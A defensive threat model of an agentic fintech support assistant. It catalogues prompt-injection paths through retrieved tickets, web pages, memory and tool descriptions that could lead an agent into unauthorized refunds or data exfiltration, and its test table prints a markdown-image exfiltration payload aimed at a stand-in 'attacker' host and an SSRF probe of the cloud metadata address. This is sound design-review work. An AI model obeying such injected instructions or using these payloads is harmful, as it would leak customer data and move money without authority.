# Threat model: an agentic AI support assistant with RAG and MCP tools

A worked, end-to-end threat model of a realistic agentic system: a customer-support copilot
for a regulated fintech that answers questions from a knowledge base, reads customer accounts,
updates tickets, sends emails and **can issue refunds**. It combines STRIDE per element with the
seven-layer [CSA MAESTRO](https://cloudsecurityalliance.org/blog/2025/02/06/agentic-ai-threat-modeling-framework-maestro)
framework for agentic AI, and maps every threat to [MITRE ATLAS](https://atlas.mitre.org/)
techniques and the [OWASP Top 10 for LLM Applications 2025](https://genai.owasp.org/llm-top-10/).

The goal is a model a security team could actually take into a design review: explicit trust
boundaries, a scored threat register, design-level mitigations rather than "add a filter", and a
way to verify each control. The [template](TEMPLATE.md) lets you run the same process on your
own system. Background on why STRIDE alone misses agent-specific risk:
[From STRIDE to MAESTRO](https://medium.com/@parvbajaj2000/from-stride-to-maestro-why-traditional-threat-modeling-falls-short-for-agentic-ai-d7e0b31923e7).

**Contents:** [System](#1-system-under-review) ·
[Data flow and trust boundaries](#2-data-flow-diagram-and-trust-boundaries) ·
[Assets](#3-assets) · [Method](#4-method) · [Threat register](#5-threat-register) ·
[Design principles](#6-five-design-decisions-that-remove-most-of-the-risk) ·
[Roadmap](#7-mitigation-roadmap) · [Verification](#8-verification) ·
[Residual risk](#9-residual-risk-and-assumptions)

---

## 1. System under review

**Helpdesk Copilot** handles customer chats on the website and assists human support staff in an
internal console.

| Component | Role | Notes |
|---|---|---|
| Chat widget | Customer-facing UI | Authenticated customers only; renders model output as markdown |
| Agent console | Internal UI for support staff | Staff can approve actions the agent proposes |
| Orchestrator | Agent loop: builds context, calls the LLM, executes tool calls | Holds the session principal (who the customer is) |
| LLM provider | Hosted foundation model (third party) | Receives prompts containing customer data |
| Retrieval (RAG) | Vector index over help-center articles and resolved tickets | Ingestion job pulls from the CMS and ticketing system |
| Conversation memory | Per-customer summaries reused in later sessions | Written by the agent |
| MCP tool servers | `accounts` (read profile, balance, transactions) · `tickets` (read/write) · `refunds` (issue refund) · `email` (send to customer) · `web_fetch` (fetch URLs customers paste) | Each wraps an internal API with its own credentials |
| Config repo and CI | System prompt, tool allowlist, MCP server versions | Deployed by pipeline |
| Observability | Prompt, tool-call and response logs | Shipped to the logging platform |

Out of scope: the foundation model's training, the provider's infrastructure, and the corporate
identity provider (assumed sound).

## 2. Data flow diagram and trust boundaries

```mermaid
flowchart LR
    subgraph TB1["TB1: Internet (untrusted)"]
        C([Customer])
        WEB[(Public web pages)]
    end
    subgraph TB2["TB2: Edge"]
        W[Chat widget]
    end
    subgraph TB3["TB3: Application zone"]
        O[Orchestrator / agent loop]
        M[(Conversation memory)]
        V[(Vector index)]
        I[Ingestion job]
        L[(Logs)]
        S([Support staff]) --> K[Agent console]
    end
    subgraph TB4["TB4: Privileged tool zone"]
        A[accounts MCP]
        T[tickets MCP]
        R[refunds MCP]
        E[email MCP]
        F[web_fetch MCP]
    end
    subgraph TB5["TB5: Third party"]
        P[LLM provider]
    end
    subgraph TB6["TB6: Content sources (semi-trusted)"]
        CMS[(Help-center CMS)]
        TK[(Ticket history)]
    end
    subgraph TB7["TB7: Supply chain"]
        G[(Config repo + CI)]
        PKG[(MCP server packages)]
    end

    C -- chat --> W -- messages --> O
    K -- review / approve --> O
    O -- prompt + context --> P -- completion + tool calls --> O
    O -- query --> V
    O <-- read/write --> M
    O -- tool calls --> A & T & R & E & F
    F -- fetch --> WEB
    CMS & TK --> I --> V
    O --> L
    G -- prompt, tool allowlist --> O
    PKG -- installed --> A & T & R & E & F
```

| Boundary | What crosses it | Why it matters |
|---|---|---|
| TB1 to TB2 | Customer messages | Direct prompt injection, abuse, cost attacks |
| TB2/TB3 to TB5 | Prompts with PII and account data | Data residency, retention, provider compromise |
| TB5 to TB3 | Model output, **tool-call decisions** | Model output is attacker-influenced; it must not carry authority |
| TB3 to TB4 | Tool invocations | The model's choices become real side effects (money, email, data) |
| TB6 to TB3 | Retrieved documents and past tickets | **Indirect** prompt injection: anyone who can write a ticket writes into the prompt |
| TB1 to TB4 | Fetched web pages (via `web_fetch`) | Indirect injection and SSRF |
| TB7 to TB3/TB4 | Prompts, config, third-party MCP packages | Supply chain: tool poisoning, rug pulls, config tampering |

## 3. Assets

| Asset | Why an attacker wants it | Impact if lost |
|---|---|---|
| Refund capability | Direct financial gain | Financial loss, regulatory reporting |
| Customer PII, balances, transactions | Fraud, account takeover, resale | Breach notification, regulatory fines |
| Outbound email channel | Phishing from a trusted domain, data exfiltration | Customer harm, brand damage |
| Staff console sessions | Approve actions, read any customer | Full compromise of support operations |
| LLM and tool credentials | Paid inference, direct API access | Cost, lateral movement |
| System prompt and tool config | Understand and steer the agent | Enables targeted attacks (low direct value) |
| Audit trail | Hide fraud | Inability to investigate or prove what happened |

## 4. Method

1. Decompose the system into DFD elements and trust boundaries (above).
2. **STRIDE per element** for classic threats (Spoofing, Tampering, Repudiation, Information
   disclosure, Denial of service, Elevation of privilege).
3. **MAESTRO layers** to catch agent-specific threats STRIDE does not prompt for:
   L1 Foundation models · L2 Data operations · L3 Agent frameworks · L4 Deployment and
   infrastructure · L5 Evaluation and observability · L6 Security and compliance ·
   L7 Agent ecosystem.
4. Map each threat to MITRE ATLAS techniques and OWASP LLM Top 10 entries so it connects to
   shared threat intelligence and existing controls catalogues.
5. Score **Likelihood (L)** and **Impact (I)** on 1 to 3; risk = L x I:
   1-2 Low, 3-4 Medium, 6 High, 9 Critical.
6. Prefer mitigations that hold **even if the model is fully compromised by prompt injection**.
   Filters and prompt hardening reduce likelihood; they are never the only control on a
   high-impact path.

## 5. Threat register

| ID | Threat | Element | STRIDE | MAESTRO | ATLAS | OWASP | L | I | Risk |
|---|---|---|---|---|---|---|---|---|---|
| T01 | Instructions planted in a ticket or KB article are retrieved and make the agent issue a refund | RAG to orchestrator to `refunds` | T, E | L2, L3 | AML.T0051.001, AML.T0070, AML.T0053 | LLM01, LLM06 | 3 | 3 | **Critical** |
| T02 | Injected instructions make the agent email account data to an attacker | orchestrator to `email` | I | L3 | AML.T0086, AML.T0057 | LLM02, LLM06 | 3 | 3 | **Critical** |
| T03 | Model emits a markdown image whose URL carries chat data; the widget renders it (zero-click exfiltration) | orchestrator to widget | I | L3, L4 | AML.T0077 | LLM05 | 3 | 2 | **High** |
| T04 | Agent looks up a customer ID taken from the conversation, not the session: cross-customer data access (confused deputy) | `accounts` | E, I | L3 | AML.T0053 | LLM06, LLM02 | 3 | 3 | **Critical** |
| T05 | A third-party MCP server package is compromised or changes its tool descriptions after review (rug pull) | `PKG` to tool zone | T | L7 | AML.T0010.005, AML.T0011.002 | LLM03 | 2 | 3 | **High** |
| T06 | A low-trust tool's description rewrites how the agent uses `refunds` or `email` (tool shadowing) | tool descriptions in context | T, E | L3, L7 | AML.T0011.002, AML.T0084.001 | LLM01 | 2 | 3 | **High** |
| T07 | `web_fetch` is steered to cloud metadata or internal admin endpoints (SSRF) | `web_fetch` | I, E | L4 | AML.T0053 | LLM06 | 2 | 3 | **High** |
| T08 | A fetched web page carries indirect injection | `web_fetch` to context | T | L3 | AML.T0051.001, AML.T0066 | LLM01 | 3 | 2 | **High** |
| T09 | Help-center CMS or feedback forms poisoned with false or instructional entries | ingestion to vector index | T | L2 | AML.T0070, AML.T0071 | LLM04, LLM08 | 2 | 2 | Medium |
| T10 | An injected instruction is saved to conversation memory and replays in future sessions | memory | T | L2, L3 | AML.T0080.000 | LLM01 | 2 | 3 | **High** |
| T11 | Vector or memory query missing a customer filter returns another customer's data | vector index, memory | I | L2 | AML.T0085.000 | LLM08, LLM02 | 2 | 3 | **High** |
| T12 | LLM and tool credentials stored in MCP or agent configs are read by other processes or leaked | config, tool zone | I | L4 | AML.T0083, AML.T0055 | LLM02 | 2 | 3 | **High** |
| T13 | System prompt or tool allowlist modified through the config repo | config repo to orchestrator | T | L4, L6 | AML.T0081 | LLM03 | 1 | 3 | Medium |
| T14 | Attacker drives long tool chains to exhaust budget or rate limits (denial of wallet) | orchestrator, provider | D | L4 | AML.T0048.000 | LLM10 | 3 | 1 | Medium |
| T15 | PII in prompts retained or processed by the provider outside agreed terms | orchestrator to provider | I | L1, L6 | AML.T0057 | LLM02 | 2 | 2 | Medium |
| T16 | Prompt and tool-output logs collect PII and secrets in the logging platform | logs | I | L5 | AML.T0057 | LLM02 | 3 | 2 | **High** |
| T17 | A refund or email cannot be attributed to a user, document or approval (no usable audit trail) | orchestrator, tools | R | L5 | (n/a) | LLM06 | 2 | 2 | Medium |
| T18 | Agent invents a policy and commits to a refund or gives financial advice | orchestrator to customer | (n/a) | L1, L3 | AML.T0048.001 | LLM09 | 3 | 2 | **High** |
| T19 | Model output rendered unescaped in the staff console: XSS in a session that can approve refunds | console | E | L3 | AML.T0077, AML.T0067 | LLM05 | 2 | 3 | **High** |
| T20 | `tickets` MCP token has admin scope (export all, delete), far beyond what the agent needs | `tickets` | E | L4 | AML.T0053 | LLM06 | 2 | 3 | **High** |
| T21 | Agent writes injected text into tickets or emails that other agents later process (self-replicating prompt) | tickets, email | T | L3, L7 | AML.T0061 | LLM01 | 1 | 3 | Medium |
| T22 | A self-hosted embedding or reranking model loads with pickle or `trust_remote_code` | model artefacts | T, E | L1, L7 | AML.T0010.003, AML.T0011.000 | LLM03 | 1 | 3 | Medium |
| T23 | Attacker extracts the system prompt and tool list to plan targeted attacks | orchestrator | I | L1 | AML.T0056, AML.T0084.001 | LLM07 | 3 | 1 | Medium |

### Mitigations and verification per threat

| ID | Mitigations (design first, detection second) | How to verify |
|---|---|---|
| T01 | Refund decisions made by a **deterministic policy service**, not the model: amount caps, eligibility rules, customer identity from the session. Above the cap, a human approves in the console with the evidence shown. Retrieved content is passed as delimited data, and agents that read untrusted content cannot call `refunds` directly (plan/execute split). | Red-team cases: injected refund instructions in tickets and KB articles must never produce a refund without approval. Unit tests on the policy service. |
| T02 | `email` sends only to the **verified address on the authenticated account**; recipient is not a model argument. Templates for sensitive content; outbound DLP; per-session send limits. | Test that the `to` field cannot be influenced by conversation text. Alert on sends with account data. |
| T03 | Render model output as text or sanitized markdown **without images**; proxy any allowed images. CSP `img-src 'self'`. Links shown with full URL and not auto-followed. | Browser test: `![x](https://attacker/?d=...)` in a response produces no outbound request. |
| T04 | Tools receive the **session principal from the orchestrator out of band** (signed context), never a customer ID from the model. Authorization is enforced in the tool service. | Test: asking "show account 12345" as customer A returns only A's data. Semgrep: tool handlers must not read customer IDs from arguments. |
| T05 | Pin exact MCP server versions; mirror packages to an internal registry; **pin reviewed tool definitions** and fail CI on change; review diffs before upgrades. | [`mcp-audit`](https://github.com/parvbajaj10/mcp-audit) MCP002/MCP003 (pinning) and MCP111/MCP112 (lockfile) in CI. |
| T06 | Separate agents or tool sets by trust level; keep high-impact tools out of any context that also loads third-party tools; review tool descriptions as code. | `mcp-audit` MCP101 to MCP107 (poisoning, shadowing, invisible Unicode). |
| T07 | `web_fetch` goes through an **egress proxy** with a domain allowlist; block private, loopback and link-local ranges after DNS resolution; no credentials in the fetch service. | [`llm-security-semgrep`](https://github.com/parvbajaj10/llm-security-semgrep) `mcp-tool-ssrf`; test requests to `169.254.169.254` are refused. |
| T08 | Fetched content summarised by a tool-less model before entering the main context; content marked as untrusted data; same action controls as T01/T02. | Injection corpus run against `web_fetch` responses in CI. |
| T09 | Ingest only reviewed sources; record provenance per chunk; separate indexes by trust level; exclude customer-submitted text from the KB index. | Ingestion audit; canary documents with instructions must not change agent behaviour. |
| T10 | Memory stores **structured facts** extracted by validated code paths, not free text from the model; TTL; customers can view and clear memory. | Test: an instruction planted in session 1 is absent from session 2's context. |
| T11 | Tenant/customer filters applied server-side by the retrieval service from the session principal; per-customer namespaces for memory. | Cross-customer retrieval tests; query logs checked for missing filters. |
| T12 | Credentials from a secrets manager or workload identity; nothing in config files; short-lived tokens per tool. | `mcp-audit` MCP001/MCP005; gitleaks on the config repo. |
| T13 | CODEOWNERS on prompts and tool config, required review, signed commits; deploy only from protected branches; alert on config drift. | Branch protection checks; config hash in every audit record. |
| T14 | Per-session limits on tokens, tool calls and loop iterations; per-customer rate limits; spend alerts at the provider. | Load test with adversarial loops; budget exhaustion ends the session cleanly. |
| T15 | Zero-retention and no-training terms with the provider; redact or tokenise identifiers not needed for the answer; regional processing where required. | Contract review; prompt sampling for unnecessary PII. |
| T16 | Structured logging with field-level redaction; separate restricted store for full transcripts; retention limits. | Log sampling; secret scanning on log streams. |
| T17 | Append-only audit record per action: session principal, model and prompt version, retrieved document IDs, tool arguments, policy decision, approver. | Reconstruct a sample refund end to end from logs alone. |
| T18 | Answers grounded in retrieved policy with citations; commitments (refunds, fee waivers) only via the policy service; scoped disclaimers for financial topics. | Evaluation set of policy questions with expected answers; groundedness checks. |
| T19 | Escape all model output in the console; CSP with no inline script; staff approvals re-authenticated for high-value actions. | `llm-security-semgrep` `llm-output-to-html` / `js-llm-output-to-html`; XSS payloads in transcripts. |
| T20 | Least-privilege tokens per tool (read vs write split, no export or delete); one credential per tool service. | Scope review; attempt admin operations through the agent. |
| T21 | Mark agent-generated content and never treat it as instructions; downstream agents get the same untrusted-content handling. | Replay agent-written tickets through the pipeline with an injection canary. |
| T22 | `safetensors` only; `trust_remote_code` banned or pinned to reviewed revisions; models mirrored internally. | `llm-security-semgrep` `unsafe-model-deserialization`, `hf-trust-remote-code`. |
| T23 | Treat the system prompt as public: no secrets, no security-relevant logic in it. | Prompt review checklist. |

## 6. Five design decisions that remove most of the risk

Most of the register collapses into a handful of architectural choices:

1. **The model proposes, deterministic code decides.** Authorization, limits and policy live in
   services the model calls, not in the prompt. A fully injected model can ask for a refund; it
   cannot grant one. (T01, T02, T18, T20)
2. **Identity travels out of band.** The orchestrator attaches the authenticated principal to
   every tool call; tools never accept "which customer" from model arguments. This single rule
   eliminates the confused-deputy class. (T04, T11)
3. **Untrusted content never sits next to high-impact tools.** Content from tickets, documents
   and the web is processed by a constrained model or path that cannot trigger side effects
   (the [dual LLM](https://simonwillison.net/2023/Apr/25/dual-llm-pattern/) /
   plan-then-execute family; see also
   [CaMeL](https://arxiv.org/abs/2503.18813)). (T01, T06, T08, T10, T21)
4. **Model output is untrusted output.** Escape it, never render remote images from it, never
   execute it, never fetch URLs from it without an egress policy. (T03, T07, T19)
5. **Everything the agent does is budgeted, pinned and attributable.** Versions and tool
   definitions are pinned and checked in CI, every action leaves an audit record, and every
   session has hard limits. (T05, T12, T13, T14, T17)

## 7. Mitigation roadmap

| Priority | Before | Items |
|---|---|---|
| **P0** | Launch | Session-bound identity in all tools (T04, T11) · refund policy service and human approval (T01) · verified-recipient email (T02) · safe rendering in widget and console (T03, T19) · egress proxy for `web_fetch` (T07) · secrets out of config (T12) |
| **P1** | First 30 days | MCP pinning and tool-definition lockfile in CI (T05, T06) · trust-separated retrieval and fetch summarisation (T08, T09) · structured memory (T10) · budgets and rate limits (T14) · audit records (T17) · least-privilege tool tokens (T20) |
| **P2** | First quarter | Provider data terms and redaction (T15) · log redaction (T16) · grounded policy answers and evaluations (T18) · agent-output marking (T21) · model artefact policy (T22) · config repo protections (T13) |

## 8. Verification

Controls are only as good as their tests. This model is designed to be verified continuously:

- **Static checks in CI**: [`mcp-audit`](https://github.com/parvbajaj10/mcp-audit) for MCP
  configuration and tool definitions (T05, T06, T12) and
  [`llm-security-semgrep`](https://github.com/parvbajaj10/llm-security-semgrep) for the code paths
  that handle model output and tool arguments (T07, T19, T22).
- **Abuse-case tests**: each Critical and High threat has at least one automated adversarial
  test (an injection planted in a ticket, a KB article, a fetched page, or memory) asserting the
  *side effect* does not happen. Assert on outcomes (no refund, no email, no request), not on
  what the model says.
- **Detection**: alerts on refunds without approval records, emails to non-account addresses,
  egress-proxy denials from `web_fetch`, tool-definition hash changes and budget exhaustion.
- **Re-review triggers**: a new tool, a new content source, a new model or provider, or any
  change to who can write into the agent's context.

## 9. Residual risk and assumptions

- Prompt injection is not solved. The design limits **what** a successful injection can do; it
  does not prevent the model from being steered. Expect injected content to influence answers
  (misinformation, T18) even when it cannot cause side effects.
- Human approval only works if approvers see the evidence (source documents, the exact action)
  and are not flooded; approval fatigue is a real residual risk.
- The provider is trusted to honour data-processing terms (T15).
- Assumes the identity provider, the policy service and the tool APIs are themselves secure;
  they are separate review scopes.

---

*Reusable process and blank tables: [TEMPLATE.md](TEMPLATE.md). Licensed CC BY 4.0, so you can
adapt it with attribution.*
